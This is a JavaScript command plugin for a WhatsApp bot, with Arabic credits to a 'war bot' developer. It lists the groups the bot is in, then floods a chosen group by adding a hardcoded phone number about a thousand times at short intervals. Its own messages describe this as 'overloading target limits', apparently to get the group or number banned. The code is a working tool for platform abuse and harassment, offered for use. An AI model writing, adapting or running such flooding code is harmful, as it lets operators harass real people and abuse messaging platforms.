/* حقوق حرب مطور بوت انيا المظه و بوت حرب و بوت بوتشي و بوت ايرين حالياً 

https://whatsapp.com/channel/0029Vb7qhjY3mFXxq9LZee1m

لاتحذف السطرين دول بالحب 🐦♥️
*/

const TARGET_NUMBERS = [
    '201128344087',
];

if (!global.activeSpams) global.activeSpams = new Map();

const handler = async (m, { conn, text, args, isDeveloper, isOwner }) => {
    const jid = m.chat;
    const sub = (text || args?.[0] || '').trim();

    const isDev = isDeveloper || isOwner || m.fromMe;
    if (!isDev) return m.reply('❌ ACCESS DENIED: Developer only.');

    if (!sub) {
        await m.reply('🔄 [SYSTEM] Fetching active target sectors...');
        try {
            const groupMetadatas = await conn.groupFetchAllParticipating();
            const groups = Object.values(groupMetadatas);
            if (groups.length === 0) return m.reply('⚠️ [SYSTEM] No active target clusters found.');

            let txt = '⚡ *TARGET SECTORS (GROUPS):*\n';
            groups.forEach((g, i) => {
                txt += `\n┌ 🎯 *Target [${i + 1}]* : ${g.subject || 'Unknown'}\n` +
                       `└ 👥 Nodes Active : ${g.participants.length}`;
            });
            txt += '\n\n💻 *EXECUTION:* `.تبنيد <target_number>`';
            return m.reply(txt);
        } catch (e) {
            return m.reply(`❌ [ERROR] Failed to fetch targets: ${e.message}`);
        }
    }

    if (sub === 'ايقاف' || sub === 'stop') {
        if (global.activeSpams.has(jid)) {
            global.activeSpams.set(jid, false);
            return m.reply('🛑 [ABORT] Termination sequence halted by operator.');
        }
        return m.reply('⚠️ [SYSTEM] No active execution loop found.');
    }

    const groupIndex = parseInt(sub) - 1;

    try {
        const groupMetadatas = await conn.groupFetchAllParticipating();
        const groups = Object.values(groupMetadatas);

        if (isNaN(groupIndex) || groupIndex < 0 || groupIndex >= groups.length) {
            return m.reply('❌ [ERROR] Invalid target index. Use `.تبنيد` to list clusters.');
        }

        const targetGroup = groups[groupIndex];
        const targetJid = targetGroup.id;

        global.activeSpams.set(jid, true);

        await conn.sendMessage(jid, {
            text: `⚠️ [EXECUTION PROTOCOL INITIALIZED]\n\n` +
                  `🚀 Target Locked: *${targetGroup.subject}*\n` +
                  `🔥 Status: *FLOODING ACTIVE*\n` +
                  `🎯 Vectors Loaded: *${TARGET_NUMBERS.length}*\n\n` +
                  `_System is overloading target limits..._\n\n` +
                  `To abort, send: \`.تبنيد ايقاف\``,
        }, { quoted: m });

        (async () => {
            let count = 0;
            while (global.activeSpams.get(jid) === true) {
                try {
                    const rawNum = TARGET_NUMBERS[count % TARGET_NUMBERS.length];
                    const targetUserJid = `${rawNum}@s.whatsapp.net`;

                    await conn.groupParticipantsUpdate(targetJid, [targetUserJid], 'add');
                    count++;
                    await new Promise(r => setTimeout(r, 700));
                } catch {
                    await new Promise(r => setTimeout(r, 400));
                }
                if (count > 1000) break;
            }
            global.activeSpams.set(jid, false);
        })();

    } catch (e) {
        return m.reply(`❌ [CRITICAL ERROR]: ${e.message}`);
    }
};

handler.help = ['تبنيد']
handler.tags = ['owner']
handler.command = /^(تبنيد|ban-group)$/i
handler.developer = true
handler.owner = true

export default handler
